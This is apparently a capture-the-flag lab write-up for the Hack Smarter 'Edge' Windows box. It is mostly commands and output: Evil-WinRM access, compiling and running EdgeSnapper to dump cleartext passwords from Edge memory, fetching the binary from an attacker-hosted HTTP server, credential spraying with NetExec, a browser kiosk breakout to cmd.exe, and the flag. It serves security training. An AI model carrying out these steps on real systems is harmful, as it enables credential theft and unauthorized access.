---
title: 'Edge'
date: '2026-12-07'
excerpt: 'Easy - Windows'
prog: 'Hack Smarter Labs - December 2026'
type: 'labs'
---

<div class="writeup-header">
<div class="writeup-header-text">
<div class="writeup-org">Hack Smarter</div>
<h1 class="writeup-title">Edge</h1>
<div class="writeup-date">December 2026 &middot; Labs</div>
</div>
</div>
<p class="lead mb-4"><b>Objective</b><br />
Vantara is a private company formed in 2024 by Billionaire Blairo Maggi's nephew, Ênio Rezende, under the Hut 8 / private equity umbrella. It operates as a hyperscale data center and AI infrastructure company.
<br />
Vantara is positioning itself as a vertically integrated AI infrastructure provider owning the physical layer (land, power, buildings) through to the compute layer competing in the same space as CoreWeave, DataBank, and similar operators.
<br />
You have been asked to conduct a Penetration Test against the organization.
<br /><br />
<b>Initial Access</b>
The client wants you to do an "assumed breach" pentest, so they have provided you with starting credentials.

```txt
Username: jmorris
Password: Fabricat!on2024
```
</p>


<h4 class="mb-3">Tasks</h4>
<p class="mb-2"><strong>Question 1:</strong> What is the flag?</p>
<p class="mb-3">We start with running a Nmap scan.</p>

```console
user@debian:~/edge$ nmap -sC -sV -A 10.1.101.197 -Pn
Starting Nmap 7.95 ( https://nmap.org ) at 2026-12-07 13:42 +08
Nmap scan report for 10.1.101.197
Host is up (0.31s latency).
Not shown: 996 filtered tcp ports (no-response)
PORT     STATE SERVICE       VERSION
135/tcp  open  msrpc         Microsoft Windows RPC
445/tcp  open  microsoft-ds?
3389/tcp open  ms-wbt-server
| ssl-cert: Subject: commonName=VantaraOps
| Not valid before: 2026-12-06T05:36:45
|_Not valid after:  2027-06-07T05:36:45
| rdp-ntlm-info: 
|   Target_Name: VANTARAOPS
|   NetBIOS_Domain_Name: VANTARAOPS
|   NetBIOS_Computer_Name: VANTARAOPS
|   DNS_Domain_Name: VantaraOps
|   DNS_Computer_Name: VantaraOps
|   Product_Version: 10.0.26100
|_  System_Time: 2026-12-07T05:43:18+00:00
|_ssl-date: TLS randomness does not represent time
5985/tcp open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-server-header: Microsoft-HTTPAPI/2.0
|_http-title: Not Found
1 service unrecognized despite returning data. If you know the service/version, please submit the following fingerprint at https://nmap.org/cgi-bin/submit.cgi?new-service :
SF-Port3389-TCP:V=7.95%I=7%D=12/7%Time=6B164768%P=x86_64-pc-linux-gnu%r(Te
SF:rminalServerCookie,13,"\x03\0\0\x13\x0e\xd0\0\0\x124\0\x02/\x08\0\x02\0
SF:\0\0");
Service Info: OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
| smb2-time: 
|   date: 2026-12-07T05:43:20
|_  start_date: N/A
| smb2-security-mode: 
|   3:1:1: 
|_    Message signing enabled but not required

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 86.12 seconds
```

<p class="mb-3">Since we are provided with credentials, we test our access to the target with Evil-WinRM. Checking our privileges reveals that we have no special privileges.</p>

```console
user@debian:~/edge$ evil-winrm -i 10.1.101.197 -u jmorris -p 'Fabricat!on2024'
                                        
Evil-WinRM shell v4.1
                                        
Info: Establishing connection to remote endpoint
                                        
Info: Connection successful
*Evil-WinRM* PS C:\Users\jmorris.EC2AMAZ-RF8VAN5\Documents> whoami /priv

PRIVILEGES INFORMATION
----------------------

Privilege Name                Description                    State
============================= ============================== =======
SeChangeNotifyPrivilege       Bypass traverse checking       Enabled
SeIncreaseWorkingSetPrivilege Increase a process working set Enabled
```

<p class="mb-3">Checking for running processes reveals that Microsoft Edge is running.</p>

```console
*Evil-WinRM* PS C:\Users\jmorris.EC2AMAZ-RF8VAN5\Documents> Get-Process

Handles  NPM(K)    PM(K)      WS(K)     CPU(s)     Id  SI ProcessName
-------  ------    -----      -----     ------     --  -- -----------
    122       7     1540       8412              1312   0 AggregatorHost
    190      12    19184      21232              2892   0 amazon-ssm-agent
    145      10     1644       7612              2960   0 conhost
    544      23     2000       7380               508   0 csrss
    299      15     1968       7272               580   1 csrss
    454      20     7156      29112       0.20   6300   1 ctfmon
    145       9     2148       9788              2532   0 dllhost
    773      45    37952      70656              1324   1 dwm
   2053      60    28336     132724       3.20   3500   1 explorer
     42       6     1400       5180               880   0 fontdrvhost
     42       7     1708       6000               884   1 fontdrvhost
      0       0       60          8                 0   0 Idle
   1215      25     5372      24644               732   0 lsass
    225      15     2824       4028              4240   0 MicrosoftEdgeUpdate
    116       8     2448       7128              2376   0 MpCmdRun
    380      15     8404      23028              2996   0 MpDefenderCoreService
    244      15     3168      13404              6492   0 msdtc
   1549      58    59864     169528       3.39    456   1 msedge
    183      10     9500      22608       0.14    820   1 msedge
    221      18    19200      36432       0.14   2312   1 msedge
    397      23    16812      43908       0.58   2636   1 msedge
    187      10     2808      16340       0.03   2924   1 msedge
    227      13     9340      27892       0.14   3740   1 msedge
    326      18    13368      38244       0.38   4968   1 msedge
    283      22    25620      61192       0.28   5972   1 msedge
    905     237   294644     270628              2988   0 MsMpEng
    206      39     4032      14012              6796   0 NisSrv
      0      18     5184      62112               104   0 Registry
    339      17     4752      32176       0.42   5800   1 RuntimeBroker
    404      20     5192      36888       0.28   5844   1 RuntimeBroker
    138       9     1628      14392       0.03   6440   1 RuntimeBroker
    776      36    24764      97704       1.19   5676   1 SearchHost
    428      17     6968      20660              6712   0 SecurityHealthService
    640      11     4684      11488               712   0 services
    371      19     6424      39308       0.19   4924   1 ShellHost
    508      17     5864      35708       0.88   5040   1 sihost
    178      11     2592      12352       0.03   3188   1 smartscreen
     58       4     1120       1640               368   0 smss
    453      22     5924      22276              2396   0 spoolsv
    845      38    39396     108272       1.27   5692   1 StartMenuExperienceHost
    623      21     4892      18572               344   0 svchost
    244      12     2532      12852               480   0 svchost
    911      21     6900      31828               844   0 svchost
   1011      17     5008      14796               972   0 svchost
    309      13     2888      14648              1020   0 svchost
    206      12     2276      12744              1036   0 svchost
    115       7     1280       7004              1156   0 svchost
    253       9     1808      10672              1164   0 svchost
    125      16     3264       9008              1188   0 svchost
    334      19     5076      30440              1204   0 svchost
    151       9     1724       9596              1244   0 svchost
    710      17     4076      18228              1268   0 svchost
    407      13    17188      23784              1296   0 svchost
    175      10     2016      10520              1332   0 svchost
    207      11     2472      14744              1340   0 svchost
    189      10     1884       9828              1352   0 svchost
    314      17     4084      28800              1368   0 svchost
    153       8     1312       7492              1372   0 svchost
    171      10     1804      10608              1448   0 svchost
    147       9     1564       9564              1488   0 svchost
    167      10     1820       9504              1496   0 svchost
    348      16     5504      15768              1544   0 svchost
    172      10     1768       9708              1556   0 svchost
    130       8     1340       8244              1648   0 svchost
    198      10     1860      11292              1656   0 svchost
    162       9     1548       9008              1732   0 svchost
    179       9     1552       8768              1868   0 svchost
    269      15     2752      10984              1880   0 svchost
    234      11     2084      10280              1904   0 svchost
    177      10     1760       9984              2052   0 svchost
    145       7     1544       7956              2068   0 svchost
    249      14     3192      20516              2120   0 svchost
    342      11     1944      11520              2176   0 svchost
    190      12     1964      15628              2228   0 svchost
    212      10     2100      12448              2296   0 svchost
    240      14     2196      12072              2384   0 svchost
    291      15     7720      13320              2408   0 svchost
    423      32     8668      22536              2488   0 svchost
    368      15     6152      19896              2688   0 svchost
    196      23     2828      13644              2696   0 svchost
    679      24    17780      52020              2708   0 svchost
    120       8     1400       9096              2728   0 svchost
    379      15     2728      14172              2752   0 svchost
    300       9     7312      18548              2820   0 svchost
    139       9     1500       8476              2836   0 svchost
    130       7     1268       7236              2856   0 svchost
    214      12     1796       9948              2928   0 svchost
    269      26     3172      16168              2944   0 svchost
    238      11     2848      20384              2968   0 svchost
    202      11     2100      10944              3040   0 svchost
    150      10     1972      10728              3668   0 svchost
    158      10     1732       9364              3784   0 svchost
    128       8     1540       8104              3936   0 svchost
    264      20     7800      17336              4052   0 svchost
    134       8     1588       8708              4392   0 svchost
    256      14     3300      25412              4436   0 svchost
    163       9     1628       8992              4440   0 svchost
    202      11     2832      12588              4500   0 svchost
    251      14     3264      16960              4552   0 svchost
    342      21    16188      42724              4564   0 svchost
    266      14     3228      18620              4656   0 svchost
    162      10     1908       9924              4884   0 svchost
    333      15     4348      21660       0.19   5060   1 svchost
    340      16     5440      31128       0.25   5084   1 svchost
    159      10     1656      11264              5376   0 svchost
    194      15     6324      13356              5420   0 svchost
    196      12     2580      14092              5652   0 svchost
    131       9     1672       9600              5684   0 svchost
    180      10     2784      18216       0.08   5812   1 svchost
    195      10     2556      13520              5888   0 svchost
    132       8     1480      10124       0.02   5960   1 svchost
    291      14     3804      19892              6192   0 svchost
    264      13     2772      15800       0.08   6288   1 svchost
    463      30     9820      27308              6932   0 svchost
   2201       0       40        168                 4   0 System
    350      20    15148      24140              1604   0 taskhostw
    220      22     4136      16172       0.08   3996   1 taskhostw
    277      16   199444     206124              2004   0 TiWorker
    153      10     2000       9764              3856   0 TrustedInstaller
    198      12    11876      13356              2900   0 VantaraMonitor
    160      11     1428       9432               608   0 wininit
    294      14     2936      16500               644   1 winlogon
    181      11     2552      12280              3108   0 WmiPrvSE
    762      28    57588      81060       1.00    764   0 wsmprovhost
```

<p class="mb-3">Microsoft Edge loads all saved passwords into memory in cleartext at startup and keeps them there for the entire session, even for sites the user does not visit. This behaviour is discovered by Tom Jøran Sønstebyseter Rønning. We can use the tool called EdgeSnapper to extract in-memory credentials.</p>

```console
user@debian:~/edge$ git clone https://github.com/Dragkob/EdgeSnapper.git
Cloning into 'EdgeSnapper'...
remote: Enumerating objects: 90, done.
remote: Counting objects: 100% (90/90), done.
remote: Compressing objects: 100% (78/78), done.
remote: Total 90 (delta 36), reused 0 (delta 0), pack-reused 0 (from 0)
Receiving objects: 100% (90/90), 34.73 KiB | 725.00 KiB/s, done.
Resolving deltas: 100% (36/36), done.
user@debian:~/edge$ cd EdgeSnapper/
user@debian:~/edge/EdgeSnapper$ ls
LICENSE  PathAlpa  PathBeta  README.md
user@debian:~/edge/EdgeSnapper$ x86_64-w64-mingw32-g++ PathBeta/edgeSnapper.cpp -o edgeSnapper.exe -static -static-libgcc -static-libstdc++ -ldbghelp -lpsapi
user@debian:~/edge/EdgeSnapper$ ls
edgeSnapper.exe  LICENSE  PathAlpa  PathBeta  README.md
```

<p class="mb-3">Now that the executable has been compiled, we can upload and run it in the Evil-WinRM session.</p>

```console
user@debian:~/edge$ ls
challenge_lab_edge_e.ovpn  EdgeSnapper
user@debian:~/edge$ mv EdgeSnapper/edgeSnapper.exe .
user@debian:~/edge$ ls
challenge_lab_edge_e.ovpn  EdgeSnapper  edgeSnapper.exe
user@debian:~/edge$ evil-winrm -i 10.1.101.197 -u jmorris -p 'Fabricat!on2024'
                                        
Evil-WinRM shell v4.1
                                        
Info: Establishing connection to remote endpoint
                                        
Info: Connection successful
*Evil-WinRM* PS C:\Users\jmorris.EC2AMAZ-RF8VAN5\Documents> upload edgeSnapper.exe
                                        
Info: Uploading /home/user/edge/edgeSnapper.exe to C:\Users\jmorris.EC2AMAZ-RF8VAN5\Documents\edgeSnapper.exe
                                        
Error: Upload failed. Check filenames or paths: Bad HTTP response returned from server. Body(if present): (400).
*Evil-WinRM* PS C:\Users\jmorris.EC2AMAZ-RF8VAN5\Documents> exit
                                        
Info: Exiting with code 0
user@debian:~/edge$ ls -lh edgeSnapper.exe
-rwxrwxr-x 1 user user 2.4M Dec  7 14:04 edgeSnapper.exe
```

<p class="mb-3">Apparently our upload attempt failed because of WinRM's envelope size limit. We use another approach to upload the executable. First we need to run <code>python3 -m http.server 8080</code> from the directory where <code>edgeSnapper.exe</code> is located.</p>

```console
user@debian:~/edge$ ip addr | grep inet
    ...
    [redacted]
    ...
    inet 10.200.134.239/16 scope global tun0
user@debian:~/edge$ evil-winrm -i 10.1.101.197 -u jmorris -p 'Fabricat!on2024'
                                        
Evil-WinRM shell v4.1
                                        
Info: Establishing connection to remote endpoint
                                        
Info: Connection successful
*Evil-WinRM* PS C:\Users\jmorris.EC2AMAZ-RF8VAN5\Documents> iwr -uri http://10.200.134.239:8080/edgeSnapper.exe -outfile edgeSnapper.exe
*Evil-WinRM* PS C:\Users\jmorris.EC2AMAZ-RF8VAN5\Documents> ls


    Directory: C:\Users\jmorris.EC2AMAZ-RF8VAN5\Documents


Mode                 LastWriteTime         Length Name
----                 -------------         ------ ----
-a----         12/7/2026   6:17 AM        2482804 edgeSnapper.exe


*Evil-WinRM* PS C:\Users\jmorris.EC2AMAZ-RF8VAN5\Documents> ./edgeSnapper.exe
[*] Scanning processes for msedge.exe
[+] Found msedge.exe at PID 456

[*] Creating handle to process 456
[+] Handle to process acquired!

[*] Attempting Process Snapshot...
[+] Process successfully Snapshotted!

[*] Scanning frozen snapshot regions...
------------------------------------------
Username/eMail: jmorris
Password:       1qazxsw2!QAZXSW@
------------------------------------------
Username/eMail: svc_vdi
Password:       V@ntara#Ops1
------------------------------------------
Username/eMail: sburns
Password:       875&%(#@hjdJFU823kFKh8234
------------------------------------------
Username/eMail: jmorris
Password:       JFH823*&%^&21jdsf823&$*sjksa812723
------------------------------------------
Username/eMail: jmorris
Password:       Fabricat!on2025

[*] Task complete.
```

<p class="mb-3">Now we test the credentials obtained (other than the ones belonging to <code>jmorris</code>) using NetExec.</p>

```console
user@debian:~/edge$ nxc smb 10.1.101.197 -u svc_vdi -p 'V@ntara#Ops1'
SMB         10.1.101.197    445    VANTARAOPS       [*] Windows 11 / Server 2025 Build 26100 x64 (name:VANTARAOPS) (domain:VantaraOps) (signing:False) (SMBv1:False) (Null Auth:True)
SMB         10.1.101.197    445    VANTARAOPS       [+] VantaraOps\svc_vdi:V@ntara#Ops1 
user@debian:~/edge$ nxc smb 10.1.101.197 -u sburns -p '875&%(#@hjdJFU823kFKh8234'
SMB         10.1.101.197    445    VANTARAOPS       [*] Windows 11 / Server 2025 Build 26100 x64 (name:VANTARAOPS) (domain:VantaraOps) (signing:False) (SMBv1:False) (Null Auth:True)
SMB         10.1.101.197    445    VANTARAOPS       [-] VantaraOps\sburns:875&%(#@hjdJFU823kFKh8234 STATUS_LOGON_FAILURE 
```

<p class="mb-3">Only the credentials pair <code>svc_vdi</code>:<code>V@ntara#Ops1</code> successfully authenticates. Next we attempt to log in as <code>svc_vdi</code> via Evil-WinRM and RDP, to see which works.</p>

```console
user@debian:~/edge$ evil-winrm -i 10.1.101.197 -u svc_vdi -p 'V@ntara#Ops1'
                                        
Evil-WinRM shell v4.1
                                        
Info: Establishing connection to remote endpoint
                                        
Error: Cannot establish connection to remote endpoint. Check credentials and network.
                                        
Error: WinRM::WinRMAuthorizationError: WinRM::WinRMAuthorizationError
```

<p class="mb-3">Since authentication via Evil-WinRM does not work, we move on to authentication via RDP.</p>

![Edge1](/images/edge_hacksmarter_image1.png)

![Edge2](/images/edge_hacksmarter_image2.png)

<p class="mb-3">The RDP login was successful. It turns out we are inside an internal dashboard control center. After a while of exploring, we come across the <b>Contact Support</b> tab which includes a clickable link.</p>

![Edge3](/images/edge_hacksmarter_image3.png)

<p class="mb-3">Clicking on the link requires to authenticate with the same credentials again. We repeat this until a new tab in Edge opens.</p>

![Edge4](/images/edge_hacksmarter_image4.png)

<p class="mb-3">Since our only access to the system is via the Edge browser, we open a new tab and attempt a download of <code>cmd.exe</code> by running either of these: <code>file:///C:\windows\system32\cmd.exe</code> or <code>C:\windows\system32\cmd.exe</code>.</p>

![Edge5](/images/edge_hacksmarter_image5.png)

<p class="mb-3">Clicking on it opens <code>cmd.exe</code>. We found a <code>putty.conf</code> file in the Documents folder.</p>

![Edge6](/images/edge_hacksmarter_image6.png)

<p class="mb-3">Reading it contains the credentials <code>svc_vdi_mgmt</code>:<code>56tyghbn%^TYGHBN</code>. Now we can test the credentials using NetExec.</p>

```console
user@debian:~/edge$ nxc smb 10.1.101.197 -u svc_vdi_mgmt -p '56tyghbn%^TYGHBN'
SMB         10.1.101.197    445    VANTARAOPS       [*] Windows 11 / Server 2025 Build 26100 x64 (name:VANTARAOPS) (domain:VantaraOps) (signing:False) (SMBv1:False) (Null Auth:True)
SMB         10.1.101.197    445    VANTARAOPS       [+] VantaraOps\svc_vdi_mgmt:56tyghbn%^TYGHBN (Pwn3d!)
```

<p class="mb-3">The credentials are valid. Using Evil-WinRM, we obtain a valid user session, and attempt to access the Administrator-owned folders.</p>

```console
user@debian:~/edge$ evil-winrm -i 10.1.101.197 -u svc_vdi_mgmt -p '56tyghbn%^TYGHBN'
                                        
Evil-WinRM shell v4.1
                                        
Info: Establishing connection to remote endpoint
                                        
Info: Connection successful
*Evil-WinRM* PS C:\Users\svc_vdi_mgmt\Documents> cd ../../Administrator
*Evil-WinRM* PS C:\Users\Administrator> tree /f
Folder PATH listing for volume Windows
Volume serial number is 7EC2-1A39
C:.
¦   a.ps1
¦   acl.psm1
¦   config.psd1
¦   invoke-provision.ps1
¦   users.psm1
¦   vdi.psm1
¦
+---Contacts
+---Desktop
¦       EC2 Feedback.url
¦       EC2 Microsoft Windows Guide.url
¦       Microsoft Edge.lnk
¦       root.txt
¦
+---Documents
+---Downloads
+---Favorites
¦   ¦   Bing.url
¦   ¦
¦   +---Links
+---Links
¦       Desktop.lnk
¦       Downloads.lnk
¦
+---Music
+---Pictures
+---Saved Games
+---Searches
+---Videos
*Evil-WinRM* PS C:\Users\Administrator> type Desktop/root.txt
1ts_N0t_a_BuG_1ts_a_F3atur3
```

<p class="mb-3">We finally managed to obtain the flag in <code>C:\Users\Administrator\Desktop\root.txt</code>.</p>
<p class="mb-5"><strong>Answer:</strong> 1ts_N0t_a_BuG_1ts_a_F3atur3</p>
<br />


<hr />
<section class="text-center" style="margin-top:1.5rem; margin-bottom:1.5rem;">
<p class="mb-1" style="font-style:italic; font-size:1.125rem;">See you in the next Hacking Lab.</p>
<p class="mb-0" style="font-weight:700;">@aaronamran</p>
<p class="text-muted small mt-1">December 2026</p>
</section>

<div class="writeup-nav">
</div>
</div>